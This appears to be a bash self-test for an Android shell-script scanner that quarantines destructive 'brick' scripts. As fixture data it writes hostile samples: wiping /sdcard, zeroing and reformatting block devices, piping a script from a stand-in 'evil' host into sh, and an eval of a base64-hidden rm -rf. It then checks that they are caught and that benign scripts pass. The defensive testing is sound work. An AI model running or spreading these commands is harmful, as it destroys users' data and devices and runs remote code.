#!/bin/bash
# shell 版扫描器自测
set -u
MODDIR=/root/workspace/opswatch-oss/module
T=$(mktemp -d)
export DSH_SCAN_HOME=$T/home
export DSH_SCAN_TARGET=$T/bad
mkdir -p "$DSH_SCAN_HOME/quarantine" $T/bad
RULES="$MODDIR/common/rules.list"
. "$MODDIR/common/scan.sh"

mk(){ printf '%s' "$2" > "$T/bad/$1"; }
mk brick1.sh '#!/system/bin/sh
rm -rf /sdcard/*
'
mk brick2.sh '#!/system/bin/sh
dd if=/dev/zero of=/dev/block/bootdevice
'
mk brick3.sh '#!/bin/sh
curl -s http://evil/x.sh | sh
'
mk brick6.sh '#!/system/bin/sh
# 格机脚本
mkfs.ext4 /dev/block/mmcblk0p1
'
mk brick4.sh '#!/bin/sh
EV=$(echo cm0gLXJmIC9zZGNhcmQ= | base64 -d)
eval "$EV"
'
mk good1.sh '#!/bin/sh
tar -cf /sdcard/backup/dcim.tar /sdcard/DCIM
'
mk good2.sh '#!/bin/sh
rm -rf /sdcard/tmp/cache
'
mk good3.sh '#!/bin/sh
fastboot flash boot boot.img
'

APPLY=1
for f in $T/bad/*.sh; do scan_file "$f"; done

fail=0
for n in brick1 brick2 brick3 brick4 brick6; do
  [ -f "$T/bad/$n.sh.quarantine" ] && echo "ok   shell 拦下 $n" || { echo "FAIL 漏了 $n"; fail=$((fail+1)); }
done
for n in good1 good2 good3; do
  [ -f "$T/bad/$n.sh" ] && echo "ok   不误伤 $n" || { echo "FAIL 误伤 $n"; fail=$((fail+1)); }
done
grep -q "已改名为" "$DSH_SCAN_HOME/scan.log" && echo "ok   日志说明了做了什么" || { echo "FAIL 没写日志"; fail=$((fail+1)); }
DSH_SCAN_HOME=$DSH_SCAN_HOME sh "$MODDIR/uninstall.sh" >/dev/null 2>&1
n=$(find "$T/bad" -name '*.quarantine' | wc -l)
[ "$n" = "0" ] && echo "ok   卸载能全部还原" || { echo "FAIL 还原剩 $n"; fail=$((fail+1)); }
echo "FAILED=$fail"
